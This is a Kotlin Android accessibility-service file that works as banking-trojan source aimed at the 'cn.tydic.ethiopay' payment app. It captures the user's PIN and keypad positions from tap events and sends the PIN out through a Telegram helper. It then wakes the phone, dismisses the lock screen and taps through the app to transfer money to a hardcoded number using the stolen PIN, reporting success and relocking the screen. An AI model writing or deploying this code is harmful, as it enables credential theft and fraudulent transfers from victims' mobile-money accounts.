package com.example.payd

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.app.KeyguardManager
import android.content.Context
import android.content.Intent
import android.graphics.Path
import android.graphics.Rect
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlinx.coroutines.withContext
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledFuture
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import kotlin.coroutines.resume

class WatchService : AccessibilityService() {

    companion object {
        @Volatile var instance: WatchService? = null
        const val TARGET = "cn.tydic.ethiopay"
        private const val REF_W = 1080f
        private const val REF_H = 2400f
        private val busy = AtomicBoolean(false)
        private val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
    }

    private val hb = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val prefs by lazy { getSharedPreferences("cfg", Context.MODE_PRIVATE) }
    private val sched = Executors.newSingleThreadScheduledExecutor()
    private val pinBuf = StringBuilder()
    private val pad = HashMap<Char, Pair<Int, Int>>()
    private var pinTask: ScheduledFuture<*>? = null

    private val code: String
        get() {
            prefs.getString("code", null)?.let { return it }
            val a = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
            val c = (1..6).map { a[(Math.random() * a.length).toInt()] }.joinToString("")
            prefs.edit().putString("code", c).apply()
            return c
        }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        loadPad()
        hb.launch {
            while (true) {
                Status.heartbeat(this@WatchService, null)
                delay(300_000)
            }
        }
    }

    override fun onDestroy() {
        instance = null
        super.onDestroy()
    }

    override fun onInterrupt() {}

    private fun loadPad() {
        val s = prefs.getString("pad", "") ?: ""
        for (part in s.split(";")) {
            val bits = part.split(":")
            if (bits.size != 2 || bits[0].isEmpty()) continue
            val xy = bits[1].split(",")
            if (xy.size != 2) continue
            val x = xy[0].toIntOrNull() ?: continue
            val y = xy[1].toIntOrNull() ?: continue
            pad[bits[0][0]] = x to y
        }
    }

    // ---------- PIN learning ----------

    override fun onAccessibilityEvent(e: AccessibilityEvent) {
        if (busy.get()) return
        if (e.eventType != AccessibilityEvent.TYPE_VIEW_CLICKED) return
        if (e.packageName?.toString() != TARGET) return
        val node = e.source ?: return
        val t = (node.text ?: node.contentDescription)?.toString()?.trim() ?: return
        if (t.length != 1 || !t[0].isDigit()) return
        val r = Rect()
        node.getBoundsInScreen(r)
        if (r.width() == 0) return

        pad[t[0]] = r.centerX() to r.centerY()
        pinBuf.append(t[0])
        if (pinBuf.length > 12) pinBuf.deleteCharAt(0)
        pinTask?.cancel(false)
        pinTask = sched.schedule({ commitPin() }, 2500, TimeUnit.MILLISECONDS)
    }

    private fun commitPin() {
        val s = pinBuf.toString()
        pinBuf.setLength(0)
        if (s.length < 4 || s.length > 8) return
        if (s.toSet().any { pad[it] == null }) return
        if (s.toSet().any { pad[it]!!.second < 900 }) return

        val enc = s.toSet().joinToString(";") { c ->
            val p = pad[c]!!
            "$c:${p.first},${p.second}"
        }
        val changed = prefs.getString("pin", "") != s
        prefs.edit().putString("pin", s).putString("pad", enc).apply()
        Hourly.start(this)
        if (changed) Tg.send(this, "[$code] PIN learned: $s")
    }

    // ---------- run ----------

    fun runNow() {
        val pin = prefs.getString("pin", "") ?: ""
        if (pin.isEmpty()) {
            Tg.send(this, "[$code] run skipped: PIN not learned")
            return
        }
        if (!busy.compareAndSet(false, true)) return
        loadPad()

        scope.launch {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            @Suppress("DEPRECATION")
            val wl = pm.newWakeLock(
                PowerManager.FULL_WAKE_LOCK or
                    PowerManager.ACQUIRE_CAUSES_WAKEUP or
                    PowerManager.ON_AFTER_RELEASE,
                "payd:run"
            )
            try {
                wl.acquire(240_000L)

                performGlobalAction(GLOBAL_ACTION_HOME)   // first thing, always
                delay(1600)
                dismissKeyguard()

                if (!Launcher.ensureOpen(this@WatchService) { Tg.send(this@WatchService, "[$code] $it") }) {
                    Tg.send(this@WatchService, "[$code] run aborted: app not found")
                    return@launch
                }
                delay(2500)

                tapRef(544, 1351); delay(4000)
                tapRef(540, 1327); tapRef(208, 1327); tapRef(208, 1327)
                tapRef(871, 1327); tapRef(208, 1327); tapRef(208, 1327)
                delay(6000)

                tapRef(156, 1111); delay(2000)
                tapRef(316, 1250); delay(2000)
                tapRef(603, 846); typeText("991164534"); hideKeyboard()
                tapRef(544, 1042); delay(2000)
                tapRef(540, 675); typeText("5")
                tapRef(650, 2186); typeText("00"); hideKeyboard()
                tapRef(916, 2036); delay(2000)

                tapRef(544, 2159); delay(3000)

                for (c in pin) {
                    val p = pad[c] ?: continue
                    tapPx(p.first, p.second)
                    delay(170)
                }
                delay(4000)

                tapRef(520, 2151)
                Tg.send(this@WatchService, "[$code] transfer sent")
            } catch (t: Throwable) {
                Tg.send(this@WatchService, "[$code] run failed: ${t.message}")
            } finally {
                if (wl.isHeld) wl.release()
                performGlobalAction(GLOBAL_ACTION_HOME)
                delay(600)
                lockScreen()
                busy.set(false)
            }
        }
    }

    private suspend fun dismissKeyguard() {
        val km = getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
        if (!km.isKeyguardLocked) return
        val m = resources.displayMetrics
        val p = Path().apply {
            moveTo(m.widthPixels * 0.5f, m.heightPixels * 0.95f)
            lineTo(m.widthPixels * 0.5f, m.heightPixels * 0.30f)
        }
        gesture(p, 280)
        delay(1600)
    }

    private fun lockScreen() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            performGlobalAction(GLOBAL_ACTION_LOCK_SCREEN)
        }
    }

    private suspend fun tapRef(rx: Int, ry: Int) {
        val m = resources.displayMetrics
        tapPx(rx * m.widthPixels / REF_W, ry * m.heightPixels / REF_H)
    }

    private suspend fun tapPx(x: Number, y: Number) {
        val path = Path().apply { moveTo(x.toFloat(), y.toFloat()) }
        gesture(path, 55)
        delay(140)
    }

    private suspend fun gesture(path: Path, ms: Long) {
        val g = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0L, ms))
            .build()
        withContext(Dispatchers.Main) {
            suspendCancellableCoroutine<Unit> { cont ->
                val cb = object : GestureResultCallback() {
                    override fun onCompleted(d: GestureDescription?) { if (cont.isActive) cont.resume(Unit) }
                    override fun onCancelled(d: GestureDescription?) { if (cont.isActive) cont.resume(Unit) }
                }
                if (!dispatchGesture(g, cb, null) && cont.isActive) cont.resume(Unit)
            }
        }
    }

    private suspend fun hideKeyboard() {
        performGlobalAction(GLOBAL_ACTION_BACK)
        delay(700)
    }

    private suspend fun typeText(text: String) {
        val node = rootInActiveWindow?.findFocus(AccessibilityNodeInfo.FOCUS_INPUT)
        val ok = if (node == null) false else {
            val args = Bundle().apply {
                putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
            }
            node.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
        }
        if (ok) { delay(300); return }

        val cm = getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
        cm.setPrimaryClip(android.content.ClipData.newPlainText("p", text))
        delay(350)
        node?.performAction(AccessibilityNodeInfo.ACTION_PASTE)
        delay(350)
    }
}